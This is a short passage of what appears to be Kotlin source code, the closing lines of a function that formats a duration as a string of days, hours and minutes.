        return (if (d > 0) "${d}d " else "") + "${h}h ${m}m"
    }
}
